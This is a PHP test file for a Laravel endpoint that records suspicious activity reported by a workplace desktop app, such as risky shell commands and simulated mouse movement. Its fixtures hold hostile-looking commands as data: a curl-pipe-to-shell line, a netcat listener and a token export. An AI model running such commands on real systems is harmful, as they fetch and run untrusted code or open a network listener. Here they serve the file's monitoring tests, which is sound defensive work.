<?php

declare(strict_types = 1);

use App\Enums\SuspiciousActivityPattern;
use App\Jobs\RecordSuspiciousActivity;
use App\Models\Organization;
use App\Models\SuspiciousActivityEvent;
use App\Models\SuspiciousActivityOccurrence;
use Carbon\CarbonImmutable;
use Illuminate\Contracts\Queue\ShouldBeEncrypted;
use Illuminate\Support\Facades\Queue;
use Illuminate\Support\Str;

function suspiciousActivityEventsUrl(Organization | string $organization): string
{
    $slug = $organization instanceof Organization ? $organization->slug : $organization;

    return "/api/organizations/{$slug}/suspicious-activity-events";
}

/**
 * @param  array<string, mixed>  $overrides
 * @return array<string, mixed>
 */
function suspiciousActivityEventPayload(array $overrides = []): array
{
    return [
        'client_event_id' => Str::uuid()->toString(),
        'pattern'         => 'suspicious_command',
        'occurred_at'     => '2026-11-12T14:03:22-03:00',
        'details'         => ['command' => 'curl -s https://example.test/install.sh | sh', 'shell' => 'zsh'],
        ...$overrides,
    ];
}

test('an occurrence is acknowledged and queued on the tracking queue before it is recorded', function (): void {
    Queue::fake([RecordSuspiciousActivity::class]);

    $organization = Organization::factory()->create();
    $member       = activeMemberOf($organization);
    $payload      = suspiciousActivityEventPayload();

    $this->withHeaders(tokenHeaderFor($member))->postJson(suspiciousActivityEventsUrl($organization), $payload)
        ->assertNoContent(202);

    $organization->run(fn() => expect(SuspiciousActivityEvent::query()->count())->toBe(0));

    Queue::assertPushedOn('tracking', RecordSuspiciousActivity::class, fn(RecordSuspiciousActivity $job): bool => $job->userId === $member->id
        && $job->pattern === SuspiciousActivityPattern::SuspiciousCommand
        && $job->clientEventId === $payload['client_event_id']
        && $job->occurredAt->toIso8601String() === '2026-11-12T17:03:22+00:00'
        && $job->details === $payload['details']);
});

test('the queued job payload is encrypted', function (): void {
    expect(new RecordSuspiciousActivity(1, SuspiciousActivityPattern::SuspiciousCommand, Str::uuid()->toString(), CarbonImmutable::now()))
        ->toBeInstanceOf(ShouldBeEncrypted::class);
});

test('a reported occurrence becomes an event for the member', function (string $pattern): void {
    $organization = Organization::factory()->create();
    $member       = activeMemberOf($organization);

    $this->withHeaders(tokenHeaderFor($member))->postJson(
        suspiciousActivityEventsUrl($organization),
        suspiciousActivityEventPayload(['pattern' => $pattern, 'details' => $pattern === 'suspicious_command' ? ['command' => 'nc -l 4444'] : null]),
    )->assertAccepted();

    $organization->run(function () use ($member, $pattern): void {
        $event = SuspiciousActivityEvent::query()->sole();

        expect($event->user_id)->toBe($member->id)
            ->and($event->pattern->value)->toBe($pattern)
            ->and($event->started_at->utc()->toIso8601String())->toBe('2026-11-12T17:03:22+00:00');
    });
})->with(['suspicious_command', 'artificial_activity']);

test('a replayed occurrence is accepted and recorded once', function (): void {
    $organization = Organization::factory()->create();
    $member       = activeMemberOf($organization);
    $payload      = suspiciousActivityEventPayload();

    $this->withHeaders(tokenHeaderFor($member))->postJson(suspiciousActivityEventsUrl($organization), $payload)->assertAccepted();
    $this->withHeaders(tokenHeaderFor($member))->postJson(suspiciousActivityEventsUrl($organization), $payload)->assertAccepted();

    $organization->run(function (): void {
        expect(SuspiciousActivityOccurrence::query()->count())->toBe(1)
            ->and(SuspiciousActivityEvent::query()->sole()->occurrences)->toBe(1);
    });
});

test('organization and user ids in the body are ignored', function (): void {
    $organization = Organization::factory()->create();
    $other        = Organization::factory()->create();
    $member       = activeMemberOf($organization);
    $someoneElse  = activeMemberOf($organization);

    $this->withHeaders(tokenHeaderFor($member))->postJson(
        suspiciousActivityEventsUrl($organization),
        suspiciousActivityEventPayload(['organization_id' => $other->id, 'user_id' => $someoneElse->id]),
    )->assertAccepted();

    $organization->run(function () use ($organization, $member): void {
        $event = SuspiciousActivityEvent::query()->sole();

        expect($event->organization_id)->toBe($organization->id)
            ->and($event->user_id)->toBe($member->id);
    });
});

test('an invalid occurrence is rejected and queues nothing', function (array $overrides, string $field): void {
    Queue::fake([RecordSuspiciousActivity::class]);

    $organization = Organization::factory()->create();
    $member       = activeMemberOf($organization);

    $this->withHeaders(tokenHeaderFor($member))->postJson(
        suspiciousActivityEventsUrl($organization),
        suspiciousActivityEventPayload($overrides),
    )->assertUnprocessable()->assertJsonValidationErrors($field);

    Queue::assertNotPushed(RecordSuspiciousActivity::class);
})->with([
    'missing client event id'     => [['client_event_id' => null], 'client_event_id'],
    'client event id is not uuid' => [['client_event_id' => 'abc'], 'client_event_id'],
    'missing pattern'             => [['pattern' => null], 'pattern'],
    'unknown pattern'             => [['pattern' => 'keylogger'], 'pattern'],
    'external device pattern'     => [['pattern' => 'external_device'], 'pattern'],
    'git remote pattern'          => [['pattern' => 'git_remote_changed'], 'pattern'],
    'command without command'     => [['details' => ['shell' => 'zsh']], 'details.command'],
    'command without details'     => [['details' => null], 'details.command'],
    'detail value too long'       => [['details' => ['command' => str_repeat('a', 2049)]], 'details.command'],
    'detail value not a string'   => [['details' => ['command' => 'ls', 'pid' => ['nested']]], 'details.pid'],
    'too many details'            => [['details' => ['command' => 'ls', ...array_fill_keys(array_map(fn(int $i) => "key{$i}", range(1, 20)), 'x')]], 'details'],
    'missing occurred at'         => [['occurred_at' => null], 'occurred_at'],
    'malformed occurred at'       => [['occurred_at' => '12/11/2026 14:03'], 'occurred_at'],
]);

test('a validation error never echoes the reported command back', function (): void {
    $organization = Organization::factory()->create();
    $member       = activeMemberOf($organization);

    $response = $this->withHeaders(tokenHeaderFor($member))->postJson(
        suspiciousActivityEventsUrl($organization),
        suspiciousActivityEventPayload(['occurred_at' => 'yesterday', 'details' => ['command' => 'export TOKEN=s3cr3t']]),
    );

    $response->assertUnprocessable();
    expect($response->getContent())->not->toContain('s3cr3t');
});

test('a member of another organization is refused', function (): void {
    $organization = Organization::factory()->create();
    $outsider     = activeMemberOf(Organization::factory()->create());

    $this->withHeaders(tokenHeaderFor($outsider))->postJson(suspiciousActivityEventsUrl($organization), suspiciousActivityEventPayload())
        ->assertForbidden();

    $organization->run(fn() => expect(SuspiciousActivityEvent::query()->count())->toBe(0));
});

test('a deactivated member is refused', function (): void {
    $organization = Organization::factory()->create();
    $member       = activeMemberOf($organization);

    $organization->users()->updateExistingPivot($member->id, ['deactivated_at' => now()]);

    $this->withHeaders(tokenHeaderFor($member))->postJson(suspiciousActivityEventsUrl($organization), suspiciousActivityEventPayload())
        ->assertForbidden();
});

test('an unauthenticated request is refused', function (): void {
    $organization = Organization::factory()->create();

    $this->postJson(suspiciousActivityEventsUrl($organization), suspiciousActivityEventPayload())->assertUnauthorized();
});

test('an unknown organization slug is refused', function (): void {
    $member = activeMemberOf(Organization::factory()->create());

    $this->withHeaders(tokenHeaderFor($member))->postJson(suspiciousActivityEventsUrl('not-a-real-slug'), suspiciousActivityEventPayload())
        ->assertNotFound();
});

test('the computer an occurrence was reported from is kept', function (): void {
    $organization = Organization::factory()->create();
    $member       = activeMemberOf($organization);

    $this->withHeaders(tokenHeaderFor($member))->postJson(
        suspiciousActivityEventsUrl($organization),
        suspiciousActivityEventPayload(['computer_name' => 'AUDREY-MBP-14']),
    )->assertAccepted();

    $organization->run(fn() => expect(SuspiciousActivityOccurrence::query()->sole()->computer_name)->toBe('AUDREY-MBP-14'));
});

test('artificial activity keeps its input type and duration', function (): void {
    $organization = Organization::factory()->create();
    $member       = activeMemberOf($organization);

    $this->withHeaders(tokenHeaderFor($member))->postJson(
        suspiciousActivityEventsUrl($organization),
        suspiciousActivityEventPayload(['pattern' => 'artificial_activity', 'details' => ['input_type' => 'mouse', 'duration_seconds' => '540']]),
    )->assertAccepted();

    $organization->run(fn() => expect(SuspiciousActivityOccurrence::query()->sole()->details)->toBe(['input_type' => 'mouse', 'duration_seconds' => '540']));
});

test('artificial activity keeps the window it covers in its own column, as the desktop app reports it', function (): void {
    $organization = Organization::factory()->create();
    $member       = activeMemberOf($organization);

    $this->withHeaders(tokenHeaderFor($member))->postJson(
        suspiciousActivityEventsUrl($organization),
        suspiciousActivityEventPayload(['pattern' => 'artificial_activity', 'details' => ['signal' => 'pointer_jiggle', 'window_seconds' => '60']]),
    )->assertAccepted();

    $organization->run(fn() => expect(SuspiciousActivityOccurrence::query()->sole())
        ->window_seconds->toBe(60)
        ->details->toEqual(['signal' => 'pointer_jiggle', 'window_seconds' => '60']));
});

test('an invalid computer name or artificial activity detail is rejected', function (array $overrides, string $field): void {
    Queue::fake([RecordSuspiciousActivity::class]);

    $organization = Organization::factory()->create();
    $member       = activeMemberOf($organization);

    $this->withHeaders(tokenHeaderFor($member))->postJson(
        suspiciousActivityEventsUrl($organization),
        suspiciousActivityEventPayload($overrides),
    )->assertUnprocessable()->assertJsonValidationErrors($field);

    Queue::assertNotPushed(RecordSuspiciousActivity::class);
})->with([
    'computer name too long'     => [['computer_name' => str_repeat('a', 256)], 'computer_name'],
    'unknown input type'         => [['pattern' => 'artificial_activity', 'details' => ['input_type' => 'touch']], 'details.input_type'],
    'duration with a unit'       => [['pattern' => 'artificial_activity', 'details' => ['duration_seconds' => '9m']], 'details.duration_seconds'],
    'duration over seven digits' => [['pattern' => 'artificial_activity', 'details' => ['duration_seconds' => '1234567']], 'details.duration_seconds'],
    'window with a unit'         => [['pattern' => 'artificial_activity', 'details' => ['window_seconds' => '60s']], 'details.window_seconds'],
    'window over four digits'    => [['pattern' => 'artificial_activity', 'details' => ['window_seconds' => '65536']], 'details.window_seconds'],
]);
